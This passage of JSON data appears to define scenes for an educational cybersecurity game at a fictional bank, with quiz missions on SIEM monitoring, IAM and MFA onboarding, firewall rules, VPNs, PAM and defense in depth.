       "The server writes a log",
       "The SIEM looks for patterns",
       "A rule fires: ALERT",
       "The analyst responds"
      ],
      "fx": [
       {
        "o": "alert",
        "do": "screen",
        "v": [
         "#r ⚠ ALERT",
         "Failed logins ×40"
        ]
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort 6 events: suspicious or normal",
      "sec": "mon",
      "say": "**Step 4.** Events arrive on the **live feed**. Click each event and decide: **Suspicious** or **Normal**.",
      "buckets": [
       {
        "l": "Suspicious",
        "c": "#dc2626"
       },
       {
        "l": "Normal",
        "c": "#16a34a"
       }
      ],
      "items": [
       {
        "o": "e1",
        "txt": "40 failed logins in 2 minutes.",
        "b": 0,
        "why": "Repeated failed logins is a warning pattern."
       },
       {
        "o": "e2",
        "txt": "Dr. Omar logs in at 08:05 from the hospital.",
        "b": 1,
        "why": "Normal work."
       },
       {
        "o": "e3",
        "txt": "The same user logs in from two countries within 5 minutes.",
        "b": 0,
        "why": "Impossible travel."
       },
       {
        "o": "e4",
        "txt": "A nurse prints a lab report at 11:00.",
        "b": 1,
        "why": "Normal work."
       },
       {
        "o": "e5",
        "txt": "8 GB downloaded at 03:00 by a clerk.",
        "b": 0,
        "why": "A large download at night."
       },
       {
        "o": "e6",
        "txt": "Laila changes her own password.",
        "b": 1,
        "why": "Normal."
       }
      ],
      "ok": "✅ A SIEM looks for <b>patterns</b>, not for single normal events."
     },
     {
      "k": "choose",
      "t": "Say what a SIEM does",
      "sec": "mon",
      "say": "**Step 5.** Click the **SIEM**.",
      "q": "What does a SIEM do?",
      "opts": [
       "Fixes broken computers",
       "Collects logs in one place and looks for patterns",
       "Deletes all logs every day",
       "Stores the hospital’s menu"
      ],
      "ans": 1,
      "bad": {
       "0": "That is not its job.",
       "3": "No."
      },
      "ok": "✅ A <b>SIEM</b> gathers logs from many systems and looks for <b>patterns</b>; it raises an <b>alert</b> when a rule fires.",
      "on": "siem"
     },
     {
      "k": "choose",
      "t": "Say why we monitor all day",
      "sec": "mon",
      "say": "**Step 6.** Click the **24 / 7 clock**.",
      "q": "Why must monitoring run around the clock?",
      "opts": [
       "Because computers get bored",
       "Because attackers work office hours",
       "Because logs are only made at noon",
       "Attacks can happen at any hour, like 2:00 AM"
      ],
      "ans": 3,
      "bad": {
       "0": "Attacks, not boredom, are the reason.",
       "2": "Logs are made all day and night."
      },
      "ok": "✅ <b>Continuous Monitoring</b> watches systems around the clock instead of checking once a month.",
      "on": "clock"
     },
     {
      "k": "choose",
      "t": "Explain the benefits of auditing and monitoring",
      "sec": "ben",
      "say": "**Step 7.** Click the **Digital evidence** box.",
      "q": "Which is a benefit of auditing and monitoring?",
      "opts": [
       "Passwords are no longer needed",
       "Computers never need updates",
       "Nobody can ever attack",
       "Attacks are detected early and investigators get digital evidence"
      ],
      "ans": 3,
      "bad": {
       "0": "Not true.",
       "1": "Monitoring does not replace updates."
      },
      "ok": "✅ They <b>detect attacks early</b>, give <b>digital evidence</b>, and people follow the rules more carefully when actions are <b>recorded</b>.",
      "on": "evid"
     },
     {
      "k": "choose",
      "t": "Name a standard that needs logs",
      "sec": "ben",
      "say": "**Step 8.** Click the **plaque** on the wall.",
      "q": "Which standard requires organizations to keep and review security logs?",
      "opts": [
       "USB-C",
       "HTTP/2",
       "ISO 27001",
       "IEEE 802.11"
      ],
      "ans": 2,
      "bad": {
       "1": "That is a web protocol.",
       "3": "That is a Wi-Fi standard."
      },
      "ok": "✅ Many laws and standards, such as <b>ISO 27001</b>, require organizations to keep and review security logs.",
      "on": "iso"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "src1",
      "b": "siem",
      "c": "#38bdf8",
      "hidden": true,
      "arc": 0.6
     },
     {
      "id": "l2",
      "a": "fw",
      "b": "siem",
      "c": "#38bdf8",
      "hidden": true,
      "arc": 1.4
     },
     {
      "id": "l3",
      "a": "src3",
      "b": "siem",
      "c": "#38bdf8",
      "hidden": true,
      "arc": 0.8
     },
     {
      "id": "l4",
      "a": "siem",
      "b": "alert",
      "c": "#f59e0b",
      "arc": 0.6
     }
    ]
   },
   "joinerDay": {
    "title": "Joiner Day: IAM, MFA & Smart Card",
    "q": "How do identity tools give a new employee safe access?",
    "guide": "acTools",
    "icon": "🏦",
    "tag": "NAJD BANK · IT OFFICE",
    "h3": "Najd Bank — IT office, 08:00",
    "story": "You are the **IT administrator** at Najd Bank. A new employee, **Sara**, joins today as a **teller**. Give her safe access with the bank's access control tools.",
    "env": {
     "floor": "#dfe5ee",
     "wall": "#cfd9e8",
     "pat": "tile",
     "accent": "#8b0000",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "NAJD BANK · IT OFFICE",
      "nolabel": true
     },
     {
      "t": "pc",
      "id": "hr",
      "x": -5.4,
      "z": -3,
      "label": "HR Email",
      "txt": [
       "#b From: HR Office",
       "Subject: New employee",
       "",
       "Name: Sara Alharbi",
       "Job:  Bank TELLER",
       "Start: today 08:00"
      ],
      "stitle": "MAIL"
     },
     {
      "t": "pc",
      "id": "iam",
      "x": -1.6,
      "z": -3,
      "label": "IAM System",
      "txt": [
       "#b IAM CONSOLE",
       "Users: 214",
       "New:   —"
      ],
      "stitle": "IAM"
     },
     {
      "t": "table",
      "id": "tb1",
      "x": -5.6,
      "z": 0.6,
      "w": 2.4,
      "d": 1.4,
      "c": "#cbd5e1",
      "pick": false
     },
     {
      "t": "phone",
      "id": "phone",
      "x": -5.6,
      "z": 0.6,
      "y": 0.84,
      "label": "Sara's phone",
      "txt": [
       "#w Waiting…"
      ],
      "stitle": "Authenticator",
      "qr": false
     },
     {
      "t": "person",
      "id": "emp",
      "x": 5.4,
      "z": -2.2,
      "c": "#1e3a8a",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Sara · new Teller",
      "r": -12
     },
     {
      "t": "pc",
      "id": "login",
      "x": 2.2,
      "z": -3,
      "label": "Teller PC · Login",
      "txt": [
       "#b NAJD BANK LOGIN",
       "User: sara.alharbi",
       "Password: ••••••••",
       "#y Code needed…"
      ],
      "stitle": "LOGIN"
     },
     {
      "t": "printer",
      "id": "printer",
      "x": -2.2,
      "z": 0.8,
      "label": "Card Printer",
      "r": 20
     },
     {
      "t": "card",
      "id": "card",
      "x": -2.2,
      "z": 0.8,
      "y": 0.88,
      "label": "Smart card",
      "hidden": true,
      "c": "#2563eb",
      "s": 1.25
     },
     {
      "t": "door",
      "id": "door",
      "x": 6.4,
      "z": -6.45,
      "label": "Office Door",
      "c": "#7c4a24"
     },
     {
      "t": "reader",
      "id": "reader",
      "x": 8.4,
      "z": -6.3,
      "label": "Door Reader"
     },
     {
      "t": "camera",
      "id": "cctv",
      "x": -1.6,
      "z": 3.6,
      "label": "CCTV",
      "r": -20
     },
     {
      "t": "gate",
      "id": "gate",
      "x": 6,
      "z": 1.8,
      "label": "Turnstile",
      "w": 3.2
     },
     {
      "t": "table",
      "id": "tb2",
      "x": 1.6,
      "z": 0.8,
      "w": 3.4,
      "d": 1.4,
      "c": "#cbd5e1",
      "pick": false
     },
     {
      "t": "laptop",
      "id": "sso",
      "x": 1.6,
      "z": 0.8,
      "y": 0.84,
      "label": "Teller Laptop · SSO",
      "txt": [
       "#b SIGN IN",
       "#y Not signed in",
       "",
       "3 apps locked"
      ],
      "stitle": "SSO"
     },
     {
      "t": "pc",
      "id": "pm",
      "x": -5.6,
      "z": 3.6,
      "label": "Password Manager",
      "txt": [
       "#b PASSWORD VAULT",
       "#w ••••• locked"
      ],
      "stitle": "VAULT"
     },
     {
      "t": "monitor",
      "id": "app1",
      "x": 0,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.2,
      "label": "Core Banking",
      "txt": [
       "#r 🔒 LOCKED"
      ],
      "stitle": "CORE BANKING"
     },
     {
      "t": "monitor",
      "id": "app2",
      "x": 3.3,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.2,
      "label": "Staff Email",
      "txt": [
       "#r 🔒 LOCKED"
      ],
      "stitle": "STAFF EMAIL"
     },
     {
      "t": "monitor",
      "id": "app3",
      "x": -3.3,
      "z": -6.5,
      "wall": true,
      "y0": 2.5,
      "w": 2.2,
      "label": "Loan System",
      "txt": [
       "#r 🔒 LOCKED"
      ],
      "stitle": "LOANS"
     },
     {
      "t": "plant",
      "id": "pl1",
      "x": -7.4,
      "z": -5.8
     },
     {
      "t": "plant",
      "id": "pl2",
      "x": 7.8,
      "z": 4.4
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Read the HR email about the new teller",
      "sec": "ex",
      "say": "**Step 1.** Click the **HR Email** screen. Then tell the IAM system which role the new employee needs.",
      "q": "Sara Alharbi starts today as a bank teller. Which role should her account get?",
      "opts": [
       "Auditor Role",
       "Guest Role",
       "Administrator Role",
       "Teller Role"
      ],
      "ans": 3,
      "bad": {
       "0": "An auditor only reviews records. Sara serves customers.",
       "2": "An administrator can change every setting. A teller needs far less — that is the Least Privilege rule."
      },
      "ok": "✅ The email says <b>Teller</b>. The IAM system gives a job a matching <b>Teller Role</b> with only the rights that job needs.",
      "on": "hr",
      "fx": [
       {
        "o": "emp",
        "do": "badge",
        "v": "Teller · 08:00",
        "c": "#2563eb"
       }
      ]
     },
     {
      "k": "form",
      "t": "Create the account in the IAM System",
      "sec": "iam",
      "say": "**Step 2.** Click the **IAM System** screen. Create **one central account** for Sara and give it the right role.",
      "fields": [
       {
        "id": "u",
        "l": "Username",
        "opts": [
         "sara.alharbi",
         "admin",
         "teller1",
         "khalid.alamri"
        ],
        "ans": 0,
        "hint": "Use Sara’s own name — one person, one account."
       },
       {
        "id": "r",
        "l": "Role",
        "opts": [
         "Administrator Role",
         "Auditor Role",
         "Teller Role"
        ],
        "ans": 2,
        "hint": "The HR email says Teller."
       },
       {
        "id": "a",
        "l": "Accounts",
        "opts": [
         "Share the manager’s account",
         "One central IAM account",
         "A separate account in every app"
        ],
        "ans": 1,
        "hint": "IAM creates ONE account from one central place."
       }
      ],
      "ok": "✅ IAM created <b>sara.alharbi</b> with the <b>Teller Role</b> from one central place.",
      "on": "iam",
      "fx": [
       {
        "o": "iam",
        "do": "screen",
        "v": [
         "#b IAM CONSOLE",
         "Users: 215",
         "#g New: sara.alharbi",
         "#g Role: Teller"
        ]
       },
       {
        "o": "emp",
        "do": "badge",
        "v": "✔ IAM account",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "form",
      "t": "Set up MFA with the Authenticator App",
      "sec": "iam",
      "say": "**Step 3.** Click **Sara’s phone**. The Authenticator App shows a **QR code and a 6-digit code**. Type the 6-digit code to finish setting up MFA.",
      "fields": [
       {
        "id": "c",
        "l": "6-digit code on the phone",
        "text": true,
        "accept": [
         "482913",
         "482 913"
        ],
        "hint": "Read the big number on Sara’s phone screen: 482 913.",
        "ph": "6 digits"
       }
      ],
      "ok": "✅ The code matches. <b>MFA is on</b>: a password alone is no longer enough for Sara.",
      "on": "phone",
      "fx": [
       {
        "o": "emp",
        "do": "badge",
        "v": "✔ MFA on",
        "c": "#16a34a"
       }
      ],
      "pre": [
       {
        "o": "phone",
        "do": "screen",
        "v": [
         "#g 482 913",
         "#m Najd Bank",
         "#m sara.alharbi"
        ],
        "qr": true
       }
      ],
      "zoom": 2.4
     },
     {
      "k": "choose",
      "t": "Choose a second factor for MFA",
      "sec": "iam",
      "say": "**Step 4.** Click the **Teller PC login**. The password is factor one. Choose a good **second factor**.",
      "q": "Sara typed her password. Which is the best second factor?",
      "opts": [
       "Her desk number",
       "The code from the Authenticator App on her phone",
       "A second password she also knows",
       "Her username"
      ],
      "ans": 1,
      "bad": {
       "0": "Not secret and not a factor.",
       "2": "Two passwords are still “something you know”, a phishing page can steal both.",
       "3": "A username is not secret — everybody can read it."
      },
      "ok": "✅ A one-time code from something she <b>has</b> (her phone) is the second factor.",
      "on": "login",
      "fx": [
       {
        "o": "login",
        "do": "screen",
        "v": [
         "#b NAJD BANK LOGIN",
         "#g Password ✔",
         "#g Code ✔",
         "#g Welcome Sara"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Print a smart card for the office door",
      "sec": "net",
      "say": "**Step 5.** Click the **Card Printer**. Print Sara’s smart card with access to **only her work area**.",
      "fields": [
       {
        "id": "w",
        "l": "Card holder",
        "opts": [
         "Visitor",
         "Sara Alharbi",
         "Khalid Alamri (left the bank)"
        ],
        "ans": 1,
        "hint": "The card is for the new teller."
       },
       {
        "id": "a",
        "l": "Door access",
        "opts": [
         "Teller area only",
         "No doors",
         "Every door incl. the server room"
        ],
        "ans": 0,
        "hint": "Give only the doors a teller needs — Least Privilege."
       }
      ],
      "ok": "✅ The printer made Sara’s <b>smart card</b>: one holder, one work area.",
      "on": "printer",
      "fx": [
       {
        "o": "card",
        "do": "show"
       }
      ]
     },
     {
      "k": "drag",
      "t": "Open the office door with the smart card",
      "sec": "net",
      "say": "**Step 6.** Press the **smart card**, hold, and drag it onto the **Door Reader**.",
      "ok": "✅ The reader accepted the card — the lock turned <b>green</b> and the door opened.",
      "fx": [
       {
        "o": "door",
        "do": "unlock"
       },
       {
        "o": "reader",
        "do": "led",
        "v": "#22c55e"
       },
       {
        "o": "emp",
        "do": "badge",
        "v": "✔ Door open",
        "c": "#16a34a"
       }
      ],
      "nope": "That is not the door reader. Drop the card on the <b>Door Reader</b>.",
      "from": "card",
      "to": "reader"
     },
     {
      "k": "choose",
      "t": "Sign in once with Single Sign-On (SSO)",
      "sec": "iam",
      "say": "**Step 7.** Click the **Teller Laptop**. Sara must reach three bank apps. Choose how she signs in.",
      "q": "How does SSO let Sara reach Core Banking, Email and Loans?",
      "opts": [
       "The apps stay open to everyone",
       "All tellers share one password",
       "She signs in once and all three approved apps open",
       "She signs in separately to every app"
      ],
      "ans": 2,
      "bad": {
       "1": "Shared logins break the audit log.",
       "3": "That is what SSO removes — many passwords are hard to manage."
      },
      "ok": "✅ <b>SSO</b>: log in once, reach all approved apps. The three apps unlocked.",
      "on": "sso",
      "fx": [
       {
        "o": "sso",
        "do": "screen",
        "v": [
         "#b SIGN IN",
         "#g Signed in once",
         "#g sara.alharbi",
         ""
        ]
       },
       {
        "o": "app1",
        "do": "screen",
        "v": [
         "#g ✔ SIGNED IN",
         "Teller view"
        ]
       },
       {
        "o": "app2",
        "do": "screen",
        "v": [
         "#g ✔ SIGNED IN",
         "sara@najd.bank"
        ]
       },
       {
        "o": "app3",
        "do": "screen",
        "v": [
         "#g ✔ SIGNED IN",
         "Read only"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what a password manager does",
      "sec": "iam",
      "say": "**Step 8.** Click the **Password Manager** screen and answer.",
      "q": "What does a password manager do for Sara?",
      "opts": [
       "Sends her passwords to her manager",
       "Turns passwords into one-time codes",
       "Creates and stores strong, unique passwords in an encrypted vault",
       "Remembers one password for every site"
      ],
      "ans": 2,
      "bad": {
       "0": "Passwords stay private — only Sara can open her vault.",
       "3": "Reusing a password makes one leak open every account."
      },
      "ok": "✅ A <b>Password Manager</b> generates strong, unique passwords and keeps them in an <b>encrypted vault</b>.",
      "on": "pm",
      "fx": [
       {
        "o": "pm",
        "do": "screen",
        "v": [
         "#b PASSWORD VAULT",
         "#g 24 passwords",
         "#g All unique",
         "#g Vault encrypted"
        ]
       }
      ]
     },
     {
      "k": "pick",
      "t": "Name the tools for doors and rooms",
      "sec": "net",
      "say": "**Step 9.** Click the **three tools** that control or record who enters the building: **where do cards, cameras and gates sit?**",
      "on": [
       "reader",
       "cctv",
       "gate"
      ],
      "ok": "✅ <b>Smart-card reader</b>, <b>CCTV</b> camera and <b>turnstile</b> are the physical access tools: they control and record who comes in.",
      "no": {
       "printer": "A printer makes cards but does not control a door.",
       "phone": "The phone is an MFA tool, not a physical door tool."
      },
      "hint": "Think of who enters the building."
     }
    ]
   },
   "defenseDepth": {
    "title": "Defense in Depth",
    "q": "How do layers of tools protect the bank network?",
    "guide": "acTools",
    "icon": "🛡️",
    "tag": "NAJD BANK · NETWORK LAYERS",
    "h3": "Najd Bank — network room",
    "story": "An attacker is trying to reach the **bank servers**. No single tool can stop everything, so the bank uses **layers**. Build and test them.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f3a5f",
     "pat": "grid",
     "night": true,
     "accent": "#0ea5e9"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "NAJD BANK · NETWORK",
      "nolabel": true
     },
     {
      "t": "rack",
      "id": "rack",
      "x": -6.8,
      "z": -4.3,
      "label": "Bank servers"
     },
     {
      "t": "safe",
      "id": "vault",
      "x": -3.8,
      "z": -4.3,
      "label": "PAM Vault"
     },
     {
      "t": "pc",
      "id": "iam",
      "x": -0.6,
      "z": -4,
      "label": "IAM + MFA",
      "txt": [
       "#b IAM + MFA",
       "Users: 215",
       "#g MFA: ON"
      ],
      "stitle": "IAM"
     },
     {
      "t": "person",
      "id": "admin",
      "x": -3.4,
      "z": -1.2,
      "c": "#0f172a",
      "style": "suit",
      "label": "Omar · IT admin",
      "r": 15
     },
     {
      "t": "switch",
      "id": "nac",
      "x": 0.4,
      "z": -0.8,
      "label": "NAC",
      "s": 1.3
     },
     {
      "t": "fw",
      "id": "fw",
      "x": 3.6,
      "z": -0.9,
      "label": "Firewall",
      "r": 90,
      "s": 1.15
     },
     {
      "t": "monitor",
      "id": "fwlog",
      "x": 3.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.2,
      "w": 3.6,
      "label": "Firewall log",
      "txt": [
       "#r 203.0.113.45 → port 3389",
       "#r 203.0.113.45 → port 3389",
       "#y 10.0.0.15 → port 443 (ok)",
       "#r ATTACK ATTEMPTS: 37"
      ],
      "stitle": "FIREWALL LOG"
     },
     {
      "t": "cloud",
      "id": "net",
      "x": 7.2,
      "z": -4.3,
      "label": "Internet",
      "s": 1.15
     },
     {
      "t": "person",
      "id": "hacker",
      "x": 7.2,
      "z": 0.4,
      "style": "hood",
      "label": "Attacker · 203.0.113.45",
      "r": -70
     },
     {
      "t": "table",
      "id": "nt",
      "x": -1.6,
      "z": 3.6,
      "w": 8,
      "d": 1.4,
      "c": "#475569",
      "pick": false
     },
     {
      "t": "laptop",
      "id": "devA",
      "x": -3.9,
      "z": 3.6,
      "y": 0.84,
      "label": "Laptop A",
      "txt": [
       "#b LAPTOP A",
       "#g Updates: yes",
       "#g Antivirus: on"
      ],
      "stitle": "DEVICE CHECK"
     },
     {
      "t": "laptop",
      "id": "devB",
      "x": -1.6,
      "z": 3.6,
      "y": 0.84,
      "label": "Laptop B",
      "txt": [
       "#b LAPTOP B",
       "#r Updates: 14 missing",
       "#r Antivirus: off"
      ],
      "stitle": "DEVICE CHECK"
     },
     {
      "t": "laptop",
      "id": "devC",
      "x": 0.7,
      "z": 3.6,
      "y": 0.84,
      "label": "Laptop C",
      "txt": [
       "#b LAPTOP C",
       "#g Updates: yes",
       "#g Antivirus: on"
      ],
      "stitle": "DEVICE CHECK"
     },
     {
      "t": "home",
      "id": "home",
      "x": 7.6,
      "z": 3.6,
      "label": "Sara's home"
     },
     {
      "t": "laptop",
      "id": "hlap",
      "x": 4.8,
      "z": 3.6,
      "y": 0,
      "label": "Sara's laptop",
      "txt": [
       "#b HOME LAPTOP",
       "#y VPN: OFF",
       "#r Traffic is open"
      ],
      "stitle": "VPN"
     },
     {
      "t": "box",
      "id": "vpn",
      "x": 4.6,
      "z": -3.8,
      "w": 1.6,
      "h": 1.2,
      "d": 1.2,
      "c": "#0f766e",
      "label": "VPN gateway"
     },
     {
      "t": "person",
      "id": "khalid",
      "x": -5.6,
      "z": 1.4,
      "c": "#475569",
      "style": "suit",
      "label": "Khalid · left today",
      "r": -10
     },
     {
      "t": "card",
      "id": "kcard",
      "x": -3.4,
      "z": 1,
      "y": 0,
      "label": "Khalid's smart card",
      "c": "#2563eb",
      "s": 1.4
     },
     {
      "t": "laptop",
      "id": "kacct",
      "x": -7.4,
      "z": 1.2,
      "y": 0,
      "label": "Khalid's account",
      "txt": [
       "#b khalid.alamri",
       "#g Active",
       "Teller Role"
      ],
      "stitle": "ACCOUNT"
     },
     {
      "t": "camera",
      "id": "cctv",
      "x": -7.8,
      "z": -1.8,
      "label": "CCTV",
      "r": 60
     },
     {
      "t": "card",
      "id": "scard",
      "x": -5.8,
      "z": -1.2,
      "y": 0,
      "label": "Smart card",
      "c": "#7c3aed",
      "s": 1.4
     }
    ],
    "missions": [
     {
      "k": "seq",
      "t": "Put the layers in order, from the Internet inward",
      "sec": "def",
      "say": "**Step 1.** An attacker comes from the **Internet**. Click the layers he must pass, **from outside to inside**: the firewall, the NAC switch, the IAM + MFA login, and the PAM vault.",
      "on": [
       "fw",
       "nac",
       "iam",
       "vault"
      ],
      "ok": "✅ That is <b>Defense in Depth</b>: several layers, so one tool failing does not open the whole bank.",
      "steps": [
       "Firewall: filters traffic",
       "NAC: checks every device",
       "IAM + MFA: checks identity",
       "PAM: guards admin passwords"
      ]
     },
     {
      "k": "form",
      "t": "Write a firewall rule to block the attacker",
      "sec": "net",
      "say": "**Step 2.** Look at the **Firewall log**. Click the **Firewall** and write a rule that stops the attacker but keeps customers working.",
      "fields": [
       {
        "id": "a",
        "l": "Action",
        "opts": [
         "Block",
         "Allow"
        ],
        "ans": 0,
        "hint": "We want to stop the attacker."
       },
       {
        "id": "s",
        "l": "Source address",
        "opts": [
         "203.0.113.45",
         "10.0.0.15",
         "0.0.0.0 (everyone)"
        ],
        "ans": 0,
        "hint": "Use the attacker’s address from the log — blocking everyone breaks the bank."
       },
       {
        "id": "p",
        "l": "Port",
        "opts": [
         "3389 (remote desktop)",
         "443 (secure web)",
         "Any port"
        ],
        "ans": 0,
        "hint": "The log shows the attacks on port 3389."
       }
      ],
      "ok": "✅ The rule <b>BLOCK 203.0.113.45 → port 3389</b> stops the attacker and keeps customers working.",
      "on": "fw",
      "fx": [
       {
        "o": "fwlog",
        "do": "screen",
        "v": [
         "#g RULE ADDED",
         "#g BLOCK 203.0.113.45:3389",
         "#y 10.0.0.15 → port 443 (ok)",
         "#g ATTACKS BLOCKED"
        ]
       },
       {
        "o": "hacker",
        "do": "badge",
        "v": "🚫 Blocked",
        "c": "#dc2626"
       },
       {
        "o": "hacker",
        "do": "move",
        "v": [
         12,
         3.5
        ]
       },
       {
        "o": "fw",
        "do": "pulse",
        "v": 2500
       }
      ]
     },
     {
      "k": "sort",
      "t": "Check 3 devices with NAC",
      "sec": "net",
      "say": "**Step 3.** NAC checks every device that joins the network. Click each laptop and decide: **Allow** or **Block**.",
      "buckets": [
       {
        "l": "Allow",
        "c": "#16a34a"
       },
       {
        "l": "Block",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "devA",
        "txt": "Laptop A — updated, antivirus on.",
        "b": 0,
        "why": "It is healthy."
       },
       {
        "o": "devB",
        "txt": "Laptop B — 14 updates missing, antivirus off.",
        "b": 1,
        "why": "An unhealthy device must not join the network."
       },
       {
        "o": "devC",
        "txt": "Laptop C — updated, antivirus on.",
        "b": 0,
        "why": "It is healthy."
       }
      ],
      "ok": "✅ NAC allows healthy devices and blocks the others before they reach the network.",
      "fx": [
       {
        "o": "nac",
        "do": "pulse",
        "v": 2000
       }
      ],
      "hint": "NAC looks at updates and antivirus."
     },
     {
      "k": "choose",
      "t": "Connect the teller at home through the VPN",
      "sec": "net",
      "say": "**Step 4.** Sara works from home. Click **Sara’s laptop** and protect her connection to the bank.",
      "q": "Sara’s traffic crosses the open Internet. What should she turn on?",
      "opts": [
       "Nothing — her password is enough",
       "A bigger screen",
       "The VPN, to create an encrypted tunnel to the bank",
       "The firewall of her TV"
      ],
      "ans": 2,
      "bad": {
       "0": "Without a tunnel the traffic can be read on the way.",
       "1": "That does not protect the traffic.",
       "3": "Her TV is not part of this."
      },
      "ok": "✅ The <b>VPN</b> makes an <b>encrypted tunnel</b> from her laptop to the bank network.",
      "on": "hlap",
      "fx": [
       {
        "o": "hlap",
        "do": "screen",
        "v": [
         "#b HOME LAPTOP",
         "#g VPN: ON",
         "#g Tunnel encrypted"
        ]
       },
       {
        "o": "tun",
        "do": "show"
       },
       {
        "o": "hlap",
        "do": "badge",
        "v": "🔒 VPN on",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Disable every account of a teller who left",
      "sec": "ex",
      "say": "**Step 5.** Khalid **left the bank today**. Click the **IAM + MFA** screen and remove all his access the safe way.",
      "q": "What is the fastest safe way to remove all of Khalid’s access?",
      "opts": [
       "Wait until his contract ends",
       "One click in IAM disables every account, card and permission",
       "Ask each app owner by e-mail",
       "Delete his card and hope the rest expires"
      ],
      "ans": 1,
      "bad": {
       "2": "Slow, and one app may be forgotten.",
       "3": "Accounts and permissions stay open — a forgotten account is an entry point."
      },
      "ok": "✅ <b>One click in IAM</b> disabled his account, card and permissions together.",
      "on": "iam",
      "fx": [
       {
        "o": "khalid",
        "do": "badge",
        "v": "✖ Disabled",
        "c": "#dc2626"
       },
       {
        "o": "kcard",
        "do": "badge",
        "v": "✖ Card off",
        "c": "#dc2626"
       },
       {
        "o": "kacct",
        "do": "badge",
        "v": "✖ Account off",
        "c": "#dc2626"
       },
       {
        "o": "kacct",
        "do": "screen",
        "v": [
         "#b khalid.alamri",
         "#r DISABLED",
         "All access removed"
        ]
       },
       {
        "o": "khalid",
        "do": "color",
        "v": "#94a3b8"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Define Defense in Depth",
      "sec": "def",
      "say": "**Step 6.** Click the **Firewall** and answer.",
      "q": "What is “Defense in Depth”?",
      "opts": [
       "One very strong tool that does everything",
       "Several layers of tools, so one failure does not open everything",
       "Hiding the servers under the ground",
       "Buying the newest firewall every year"
      ],
      "ans": 1,
      "bad": {
       "0": "No single tool can stop every attack.",
       "2": "It is about layers of controls, not hiding."
      },
      "ok": "✅ <b>Defense in Depth</b> = several layers of tools working together.",
      "on": "fw",
      "fx": [
       {
        "o": "fw",
        "do": "pulse",
        "v": 2200
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say how PAM protects admins",
      "sec": "pam",
      "say": "**Step 7.** Click **Omar, the IT admin**. His account is very powerful.",
      "q": "How does PAM protect Omar’s admin account?",
      "opts": [
       "It removes his password",
       "It gives Omar admin rights forever",
       "It shares his password with everyone",
       "It locks the password in a vault, gives time-limited access and records the session"
      ],
      "ans": 3,
      "bad": {
       "1": "PAM gives Just-in-Time access that ends.",
       "2": "The vault keeps passwords secret."
      },
      "ok": "✅ <b>PAM</b>: vaulted password, <b>Just-in-Time</b> access for a short time, every session recorded.",
      "on": "admin",
      "fx": [
       {
        "o": "vault",
        "do": "unlock"
       },
       {
        "o": "admin",
        "do": "badge",
        "v": "⏱ 30 min access",
        "c": "#2563eb"
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort 6 tools by what they protect",
      "sec": "def",
      "say": "**Step 8.** Click each tool and decide what it protects: **Identity**, **Network**, or **Building**.",
      "buckets": [
       {
        "l": "Identity",
        "c": "#7c3aed"
       },
       {
        "l": "Network",
        "c": "#0369a1"
       },
       {
        "l": "Building",
        "c": "#b45309"
       }
      ],
      "items": [
       {
        "o": "iam",
        "txt": "IAM + MFA login.",
        "b": 0,
        "why": "Identity tools protect who the user is."
       },
       {
        "o": "fw",
        "txt": "Firewall.",
        "b": 1,
        "why": "It filters network traffic."
       },
       {
        "o": "nac",
        "txt": "NAC switch.",
        "b": 1,
        "why": "It checks devices joining the network."
       },
       {
        "o": "vpn",
        "txt": "VPN gateway.",
        "b": 1,
        "why": "It protects traffic between the user and the network."
       },
       {
        "o": "cctv",
        "txt": "CCTV camera.",
        "b": 2,
        "why": "Cameras record who enters the building."
       },
       {
        "o": "scard",
        "txt": "Smart card.",
        "b": 2,
        "why": "Cards open doors."
       }
      ],
      "ok": "✅ Every tool has a job: identity, network or building. Together they are layers.",
      "hint": "Ask: does it protect who the user is, the traffic, or the building?"
     },
     {
      "k": "choose",
      "t": "Say what a VPN creates",
      "sec": "net",
      "say": "**Step 9.** Click the **VPN gateway**.",
      "q": "What does a VPN create between a remote user and the bank?",
      "opts": [
       "An encrypted tunnel",
       "A second firewall",
       "A faster Wi-Fi signal",
       "A paper contract"
      ],
      "ans": 0,
      "bad": {
       "2": "A VPN is about privacy, not speed.",
       "3": "It is a technical connection."
      },
      "ok": "✅ A <b>VPN</b> creates an <b>encrypted tunnel</b> for remote users.",
      "on": "vpn",
      "fx": [
       {
        "o": "vpn",
        "do": "pulse",
        "v": 2000
       }
      ]
     }
    ],
    "links": [
     {
      "id": "tun",
      "a": "hlap",
      "b": "vpn",
      "c": "#22c55e",
      "t": "tunnel",
      "hidden": true,
      "arc": 1.2
     },
     {
      "id": "l1",
      "a": "net",
      "b": "fw",
      "c": "#ef4444",
      "pk": 3
     },
     {
      "id": "l2",
      "a": "fw",
      "b": "nac",
      "c": "#94a3b8",
      "pk": 2,
      "arc": 0.5
     },
     {
      "id": "l3",
      "a": "nac",
      "b": "rack",
      "c": "#94a3b8",
      "pk": 2,
      "arc": 0.8
     }
    ]
   },
   "zeroTrust": {
    "title": "Zero Trust Gateway",
    "q": "Why never trust and always verify?",
    "guide": "acTools",
    "icon": "🔐",
    "tag": "NAJD BANK · ZERO TRUST GATEWAY",
    "h3": "Najd Bank — Zero Trust gateway",
    "story": "Najd Bank follows **Zero Trust**: *never trust, always verify*. Every login is checked for **identity, device health, location and behavior** — even inside the bank's network.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f3a5f",
     "pat": "grid",
     "night": true,
     "accent": "#0ea5e9"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
